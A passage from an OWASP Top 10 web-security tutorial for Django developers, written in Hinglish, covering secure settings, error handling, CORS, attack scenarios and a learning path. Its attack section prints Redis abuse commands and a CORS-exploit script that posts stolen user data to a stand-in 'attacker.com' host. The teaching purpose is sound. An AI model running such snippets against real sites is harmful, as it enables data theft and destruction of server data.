CSP_STYLE_SRC = ("'self'", "'unsafe-inline'", 'https://fonts.googleapis.com')
CSP_SCRIPT_SRC = ("'self'", 'https://code.jquery.com')
CSP_IMG_SRC = ("'self'", 'data:', 'https:')
CSP_FONT_SRC = ("'self'", 'https://fonts.gstatic.com')
CSP_FRAME_ANCESTORS = ("'none'",)

# 9. File Upload Security
FILE_UPLOAD_MAX_MEMORY_SIZE = 2621440  # 2.5 MB
DATA_UPLOAD_MAX_MEMORY_SIZE = 2621440
FILE_UPLOAD_PERMISSIONS = 0o644
FILE_UPLOAD_DIRECTORY_PERMISSIONS = 0o755

# 10. Caching Security
CACHES = {
    'default': {
        'BACKEND': 'django.core.cache.backends.redis.RedisCache',
        'LOCATION': get_env_variable('REDIS_URL'),
        'OPTIONS': {
            'password': get_env_variable('REDIS_PASSWORD'),
            'ssl': True,
        }
    }
}
```

### 🔍 Common Misconfigurations:

```python
# Example 1: Verbose Error Messages

# ❌ BAD - Stack trace exposed
def api_view(request):
    try:
        # Some operation
        result = complex_operation()
        return JsonResponse({"data": result})
    except Exception as e:
        # ये attacker को बहुत information दे देगा!
        return JsonResponse({
            "error": str(e),
            "traceback": traceback.format_exc(),  # ❌ Sensitive!
            "file": __file__,
            "line": e.__traceback__.tb_lineno
        }, status=500)

# ✅ GOOD - User-friendly errors
import logging

logger = logging.getLogger(__name__)

def api_view_secure(request):
    try:
        result = complex_operation()
        return JsonResponse({"data": result})
    except Exception as e:
        # Log internally with full details
        logger.error(f"Error in api_view: {str(e)}", exc_info=True)
        
        # User को generic message
        return JsonResponse({
            "error": "Kuch problem hui hai. Baad mein try karo.",
            "reference_id": str(uuid.uuid4())[:8]  # For support
        }, status=500)

# Example 2: CORS Misconfiguration

from django.views.decorators.csrf import csrf_exempt
from django.http import JsonResponse

# ❌ BAD - No CORS restrictions
@csrf_exempt  # ❌ CSRF disabled!
def api_endpoint(request):
    response = JsonResponse({"data": "sensitive"})
    response['Access-Control-Allow-Origin'] = '*'  # ❌ Any website!
    return response

# ✅ GOOD - Proper CORS
from django.views.decorators.csrf import ensure_csrf_cookie
from django.middleware.csrf import get_token

@ensure_csrf_cookie
def api_endpoint_secure(request):
    # CSRF token check
    if request.method == 'POST':
        if not request.META.get('CSRF_COOKIE') == request.POST.get('csrfmiddlewaretoken'):
            return JsonResponse({"error": "CSRF token missing"}, status=403)
    
    response = JsonResponse({"data": "sensitive"})
    
    # Specific origins only
    origin = request.META.get('HTTP_ORIGIN')
    allowed_origins = ['https://yourfrontend.com', 'https://admin.yourfrontend.com']
    
    if origin in allowed_origins:
        response['Access-Control-Allow-Origin'] = origin
    
    response['Access-Control-Allow-Credentials'] = 'true'
    return response
```

### 🏗️ Secure Configuration Architecture:

```mermaid
graph TB
    subgraph "Environment Layers"
        A[Development] --> B[Staging]
        B --> C[Production]
        
        A --> D[Debug: True]
        A --> E[Local DB]
        
        B --> F[Debug: False]
        B --> G[Staging Config]
        
        C --> H[Debug: False]
        C --> I[Production Config]
        C --> J[Monitoring]
    end
    
    subgraph "Security Headers"
        K[HSTS] --> L[Strict-Transport-Security]
        M[CSP] --> N[Content-Security-Policy]
        O[XFO] --> P[X-Frame-Options]
        Q[XXP] --> R[X-XSS-Protection]
        S[CTO] --> T[X-Content-Type-Options]
    end
    
    subgraph "Infrastructure Security"
        U[Firewall] --> V[WAF]
        W[Load Balancer] --> X[SSL Termination]
        Y[CDN] --> Z[DDoS Protection]
    end
    
    subgraph "Database Security"
        AA[SSL/TLS] --> AB[Encrypted Connection]
        AC[Strong Passwords] --> AD[Regular Rotation]
        AE[Backup Encryption] --> AF[Offsite Storage]
    end
    
    C --> K
    C --> U
    C --> AA
```

### 📝 Real Misconfiguration Attacks:

```python
"""
Real Attack Scenarios due to Misconfiguration
"""

# Attack 1: Debug Mode Information Leak

"""
Attacker request bhejta hai jo error generate kare:

GET /api/user/999999 HTTP/1.1
Host: vulnerable-site.com

Response with DEBUG=True:

HTTP/1.1 500 Internal Server Error
{
    "error": "User matching query does not exist.",
    "traceback": "File \"/app/views.py\", line 45, in get_user\n    user = User.objects.get(id=user_id)\n  File \"/app/django/db/models/query.py\", line 418, in get\n    raise self.model.DoesNotExist(...)",
    "settings": {
        "DATABASES": {...},  # ❌ Database config leak!
        "SECRET_KEY": "abc123...",  # ❌ Secret key leak!
        "INSTALLED_APPS": [...],
        "MIDDLEWARE": [...]
    }
}

Attacker को सारी sensitive info मिल गई!
"""

# Attack 2: Default Credentials

"""
Scenario: Redis server default credentials पर चल रहा है

Attacker scan करता है:
nmap -p 6379 target.com

Open port मिलता है:
6379/tcp open  redis

Connect without password:
redis-cli -h target.com -p 6379

Attacker कर सकता है:
1. FLUSHALL - सारा data delete!
2. CONFIG SET - Server reconfigure!
3. EVAL - Arbitrary Lua code execute!
"""

# Attack 3: CORS Misconfiguration

"""
Scenario: API allows any origin (*)

Malicious website बनाता है:

<html>
<script>
fetch('https://vulnerable-api.com/user/data', {
    credentials: 'include'  // Session cookies भेजेगा
})
.then(response => response.json())
.then(data => {
    // Attacker के server भेज देता है
    fetch('https://attacker.com/steal', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});
</script>
</html>

User इस site पर click करते ही उनका data steal हो जाएगा!
"""
```

---

## Learning Shortcuts & Memory Tricks

### 🎯 OWASP Top 10 - याद रखने का आसान तरीका

```python
"""
OWASP Top 10 - Mnemonic Device

"ABCD SILLY SS" - याद रखो!

A - Access Control (Broken)
B - Cryptographic Failures (Broken Crypto)
C - Injection (Code Injection)
D - Insecure Design (Design Flaws)
S - Security Misconfiguration
I - Identification & Auth Failures
L - Software & Data Integrity Failures (Logging/Integrity)
L - Security Logging Failures
Y - Vulnerable Components (librarY)
S - SSRF
S - (Extra S for remembering)

# Quick Security Scan Script
def quick_security_scan():
    """10 second security check"""
    
    checks = [
        ("Debug mode off?", not settings.DEBUG),
        ("HTTPS enabled?", settings.SECURE_SSL_REDIRECT),
        ("Session cookies secure?", settings.SESSION_COOKIE_SECURE),
        ("CSRF protection?", 'csrf' in settings.MIDDLEWARE),
        ("Password hashing?", 'bcrypt' in str(settings.PASSWORD_HASHERS)),
        ("Rate limiting?", hasattr(settings, 'RATELIMIT_ENABLE')),
        ("Security headers?", 'SecurityMiddleware' in settings.MIDDLEWARE),
        ("CORS configured?", 'corsheaders' in settings.INSTALLED_APPS),
        ("Database encrypted?", 'sslmode' in str(settings.DATABASES)),
        ("Logging enabled?", hasattr(settings, 'LOGGING')),
    ]
    
    passed = sum(1 for _, result in checks if result)
    total = len(checks)
    
    print(f"Security Score: {passed}/{total}")
    
    if passed < total:
        print("⚠️ Improve these:")
        for check, result in checks:
            if not result:
                print(f"  ❌ {check}")
    else:
        print("✅ All good! Secure hai app!")

# Run daily
quick_security_scan()
```

### 📚 Learning Path

```mermaid
graph LR
    subgraph "Week 1-2: Basics"
        A[Understand OWASP] --> B[A01-A03]
        B --> C[Practice Examples]
    end
    
    subgraph "Week 3-4: Medium"
        D[A04-A06] --> E[Implement in Project]
        E --> F[Code Reviews]
    end
    
    subgraph "Week 5-6: Advanced"
        G[A07-A10] --> H[Security Testing]
        H --> I[Penetration Testing]
    end
    
    subgraph "Week 7-8: Master"
        J[All Topics] --> K[CTF Challenges]
        K --> L[Build Secure App]
    end
    
    C --> D
    F --> G
    I --> J
    L --> M[Become Security Champion!]
```

---

## 🎯 Summary - एक नज़र में OWASP Top 10

### 🔴 Critical Risks (तुरंत ठीक करो)
1. **A01: Broken Access Control** - Users ज्यादा access पा लें
2. **A03: Injection** - SQL/NoSQL/Command injection
3. **A07: Authentication Failures** - Logins कमज़ोर

### 🟡 High Risks (जल्दी ठीक करो)
4. **A02: Cryptographic Failures** - Encryption कमज़ोर
5. **A05: Security Misconfiguration** - Settings गलत
6. **A09: Logging Failures** - Monitoring नहीं

### 🟠 Medium Risks (प्लान बनाओ)
7. **A04: Insecure Design** - Design में flaws
8. **A06: Vulnerable Components** - पुराने libraries
9. **A08: Integrity Failures** - Data tampering
10. **A10: SSRF** - Server-side attacks

### 💡 Golden Rules
```
1. Never Trust User Input
2. Always Verify Identity
3. Check Permissions Every Time
4. Encrypt Everything Sensitive
5. Log All Security Events
6. Keep Everything Updated
7. Use Strong Cryptography
8. Design for Security
9. Configure Securely
10. Monitor Continuously
```

### 🏆 Success Mantra
```
"सुरक्षा कोई feature नहीं, habit है!"
"Security is not a feature, it's a habit!"
```

---

## 📖 Final Notes

OWASP Top 10 सिर्फ एक शुरुआत है। Web security एक continuous process है:

1. **Learn** - नई vulnerabilities के बारे में पढ़ते रहो
2. **Implement** - Security practices अपनाओ
3. **Test** - Regularly security testing करो
4. **Update** - नए threats के according update करो
5. **Share** - दूसरों को भी सिखाओ

**याद रखो:** एक सुरक्षित application ही एक सफल application है! 🔒

```python
# आखिरी message
print("""
╔══════════════════════════════════════╗
║        ║
║  Stay Secure, Keep Secure!           ║
║                                      ║
║  ║
║  OWASP Top 10 - At Your Fingertips   ║
╚══════════════════════════════════════╝
""")
```

**Happy Secure Coding!** 🚀